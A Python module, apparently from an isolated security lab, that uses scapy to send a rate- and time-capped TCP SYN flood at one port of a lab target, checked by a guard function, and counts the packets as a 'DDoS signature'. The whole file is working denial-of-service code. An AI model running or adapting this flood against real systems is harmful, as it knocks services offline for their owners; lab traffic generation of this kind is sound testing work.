# attacker/modules/dos.py - M2.1: bounded SYN flood -> DDOS. Lab-only (isolated lab, Pi target).

import sys
import time

from scapy.all import IP, TCP , send, RandShort

from attacker.modules.recon import load_lab, guard   # reuse the single ip

def syn_flood(target, port, duration = 10.0, pps=200):
    """Bounded SYN flood to ONE port. shortcut: rate+duration capped for lab safety (2GB Pi)."""
    pkt = IP(dst=target) / TCP(dport=port, flags="S")
    end = time.time() + duration
    sent = 0
    while time.time() < end:
        pkt[TCP].sport = int(RandShort())
        send(pkt, verbose=0)
        sent += 1
        time.sleep(1.0 / pps)
    return sent

if __name__ == "__main__":
    lab = load_lab()
    target = guard(sys.argv[1] if len(sys.argv) > 1 else lab["lab"]["pi_ip"], lab )
    port = lab["ports"]["http"]
    n = syn_flood(target, port)
    print(f"{target}:{port} sent {n} SYN packets (DDoS) signature")